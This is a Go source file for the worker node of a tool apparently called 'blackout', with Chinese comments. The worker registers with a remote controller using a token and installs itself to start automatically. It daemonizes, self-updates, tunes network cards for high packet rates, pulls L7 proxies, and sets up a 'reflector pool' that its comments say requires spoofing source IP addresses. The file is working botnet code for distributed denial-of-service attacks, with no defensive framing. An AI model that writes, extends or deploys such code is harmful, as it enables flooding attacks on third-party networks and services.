package main

import (
	"context"
	"flag"
	"fmt"
	"log"
	"os"
	"os/exec"
	"os/signal"
	"strconv"
	"strings"
	"syscall"

	"blackout/internal/attack"
	"blackout/internal/worker"
)

var (
	controllerAddr = flag.String("c", "", "Controller address (host:port)")
	authToken      = flag.String("token", "", "Worker auth token")
	install        = flag.Bool("install", false, "Install as system service (auto-start)")
	useProxy       = flag.Bool("proxy", false, "Fetch and use L7 proxies from controller")
	daemon         = flag.Bool("daemon", false, "Run in background (no nohup needed, for non-root servers)")
	httpPort       = flag.String("http-port", "8080", "Controller HTTP port (dashboard/API, default 8080)")
	noNetTune      = flag.Bool("no-net-tune", false, "Skip automatic NIC tuning (txqueuelen/ring) at startup")
	controllerCA   = flag.String("controller-ca", "", "PEM CA certificate for controller TLS (self-signed certificates)")
	controllerPin  = flag.String("controller-cert-sha256", "", "SHA-256 of controller TLS leaf certificate (quick deploy)")
	allowPlaintext = flag.Bool("allow-plaintext", false, "Allow unencrypted controller connection (legacy deployments only)")
)

func main() {
	flag.Parse()

	// 未提供 -c/-token 时从持久化配置恢复（环境迁移 reconfigure 写入）。
	// 迁移后 worker 重启/系统重启无需重新部署，自动连新 controller。
	if *controllerAddr == "" || *authToken == "" {
		if conf, ok := worker.LoadWorkerConf(); ok {
			if *controllerAddr == "" {
				*controllerAddr = conf.Controller
			}
			if *authToken == "" {
				*authToken = conf.Token
			}
			log.Printf("Loaded connection config from %s: %s", "data/worker.conf", conf.Controller)
		}
	}

	if *install {
		if *controllerAddr == "" || *authToken == "" {
			log.Fatal("--install requires -c and -token")
		}
		if err := worker.New("", *controllerAddr, *authToken, "none", 0).ConfigureTransport(*controllerCA, *allowPlaintext, *controllerPin); err != nil {
			log.Fatalf("Invalid controller transport: %v", err)
		}
		transportArgs := []string{}
		if *allowPlaintext {
			transportArgs = append(transportArgs, "-allow-plaintext")
		}
		if *controllerCA != "" {
			transportArgs = append(transportArgs, "-controller-ca", *controllerCA)
		}
		if *controllerPin != "" {
			transportArgs = append(transportArgs, "-controller-cert-sha256", *controllerPin)
		}
		if err := worker.InstallAutoStartHTTP(*controllerAddr, *authToken, *httpPort, transportArgs...); err != nil {
			log.Fatalf("Install failed: %v", err)
		}
		fmt.Println("Auto-start installed successfully.")
		return
	}

	if *controllerAddr == "" || *authToken == "" {
		fmt.Println("Usage: worker -c <controller_ip:port> -token <token> [flags]")
		fmt.Println()
		fmt.Println("Required:")
		fmt.Println("  -c       Controller address (e.g., 10.0.0.1:9090)")
		fmt.Println("  -token   Worker auth token from controller")
		fmt.Println()
		fmt.Println("Optional:")
		fmt.Println("  -proxy    Fetch and use L7 proxies from controller")
		fmt.Println("  -install  Install as auto-start system service")
		fmt.Println("  -daemon   Run in background (re-launches itself detached,")
		fmt.Println("            log: data/worker.log, pid: data/worker.pid)")
		fmt.Println()
		fmt.Println("Worker auto-detects location and enables local reflector pool")
		fmt.Println("Bandwidth: unlimited by default, auto-throttled when controller is disconnected")
		return
	}

	// 后台运行：父进程重新拉起自身（detached + 输出重定向到日志）后立即退出。
	// BLACKOUT_DAEMONIZED 环境变量防止子进程再次自启造成无限循环。
	if *daemon && os.Getenv("BLACKOUT_DAEMONIZED") == "" {
		if err := launchBackground(); err != nil {
			log.Fatalf("[daemon] failed to start in background: %v", err)
		}
		fmt.Println("Worker started in background.")
		fmt.Println("  PID: data/worker.pid   Log: data/worker.log")
		return
	}

	log.SetFlags(log.LstdFlags | log.Lshortfile)

	// root 下自动网卡调优：txqueuelen 1000→10000 + ring buffer 4096，
	// 内网高 PPS（2ms RTT）下默认发送队列极易溢出丢包、PPS 上不去。
	// 非 root / 无 ethtool 自动跳过，失败不阻塞启动。可 -no-net-tune 关闭。
	if !*noNetTune {
		worker.ApplyNetTuning()
	}

	// Windows 自更新换身：带 BLACKOUT_UPDATE_PENDING 标记的进程（正从临时
	// 路径运行）在此完成"复制到正式路径 → 拉起正式进程"的换身。
	// 必须在任何业务逻辑（踢出检测/注册等）之前执行。
	worker.FinishWindowsUpdate()

	// 清理 Windows 换身流程遗留的 .update 临时文件
	worker.CleanupUpdateTemp()

	// 已被 Controller 踢出：本地存在 data/kicked 标记 → 直接退出。
	// 防止 systemd Restart=always / daemon 自动拉起导致踢出后自动复活。
	if worker.IsKicked() {
		log.Printf("[worker] this node was kicked by controller (data/kicked exists).")
		log.Printf("[worker] delete data/kicked to re-enable, or re-install the worker.")
		return
	}

	wanIP, err := worker.GetWANIP()
	if err != nil {
		log.Printf("[!] Failed to get WAN IP: %v, using localhost", err)
		wanIP = "127.0.0.1"
	}

	workerID := strings.ReplaceAll(wanIP, ".", "-") + "-node1"

	// 自动检测地理位置
	location, err := worker.DetectLocation()
	if err != nil {
		log.Printf("[!] Failed to detect location: %v, using US as default", err)
		location = "US"
	}

	log.Printf("Worker starting")
	log.Printf("  Proposed ID: %s", workerID)
	log.Printf("  Controller:  %s", *controllerAddr)
	log.Printf("  Location:    %s (auto-detected)", location)
	log.Printf("  OS:          %s", func() string {
		if worker.IsWindows() {
			return "Windows (no IP spoofing)"
		}
		return "Linux (IP spoofing capable)"
	}())

	// 确定代理来源
	proxySource := "none"
	if *useProxy {
		proxySource = "controller"
		log.Printf("  Proxy:       enabled (from controller)")
	}

	w := worker.New(workerID, *controllerAddr, *authToken, proxySource, 0)
	w.SetHTTPPort(*httpPort)
	if err := w.ConfigureTransport(*controllerCA, *allowPlaintext, *controllerPin); err != nil {
		log.Fatalf("Invalid controller transport: %v", err)
	}

	// 反射器攻击必须伪造源 IP：平台级预判（Windows / 非 root / 编译平台
	// 不支持）时本地反射器池毫无意义，直接跳过创建（连 SQLite 库都不建）。
	// 真正能力仍由 spoof-probe 探测最终确认（见 worker.Run）。
	if !worker.IsWindows() && worker.IsRoot() && attack.SupportsSpoofing() {
		if err := w.EnableLocalPool(location); err != nil {
			log.Fatalf("Failed to enable local pool: %v", err)
		}
		log.Printf("  Local pool:  enabled")
	} else {
		log.Printf("  Local pool:  skipped (IP spoofing unavailable on this platform)")
	}

	if err := w.Connect(); err != nil {
		log.Fatalf("Failed to connect: %v", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()

	sigChan := make(chan os.Signal, 1)
	signal.Notify(sigChan, syscall.SIGINT, syscall.SIGTERM)
	go func() {
		<-sigChan
		log.Println("Shutting down...")
		cancel()
	}()

	if err := w.Run(ctx); err != nil && err != context.Canceled {
		log.Fatalf("Worker error: %v", err)
	}

	log.Println("Worker stopped")
}

// launchBackground 重新执行自身（保留全部参数），子进程脱离终端、输出写入
// data/worker.log，PID 写入 data/worker.pid，然后父进程退出。
// 非 root 小机器无需再手动 nohup ... &
func launchBackground() error {
	exe, err := os.Executable()
	if err != nil {
		return fmt.Errorf("get executable path: %w", err)
	}

	os.MkdirAll("data", 0755)
	logFile, err := os.OpenFile("data/worker.log", os.O_CREATE|os.O_WRONLY|os.O_APPEND, 0644)
	if err != nil {
		return fmt.Errorf("open log file: %w", err)
	}

	cmd := exec.Command(exe, os.Args[1:]...)
	cmd.Env = append(os.Environ(), "BLACKOUT_DAEMONIZED=1")
	cmd.Stdout = logFile
	cmd.Stderr = logFile
	cmd.Stdin = nil
	detach(cmd)

	if err := cmd.Start(); err != nil {
		logFile.Close()
		return fmt.Errorf("start background process: %w", err)
	}
	pid := cmd.Process.Pid
	logFile.Close()

	if err := os.WriteFile("data/worker.pid", []byte(strconv.Itoa(pid)), 0644); err != nil {
		log.Printf("[daemon] failed to write pid file: %v", err)
	}
	log.Printf("[daemon] background process started (pid=%d, log=data/worker.log)", pid)
	return nil
}
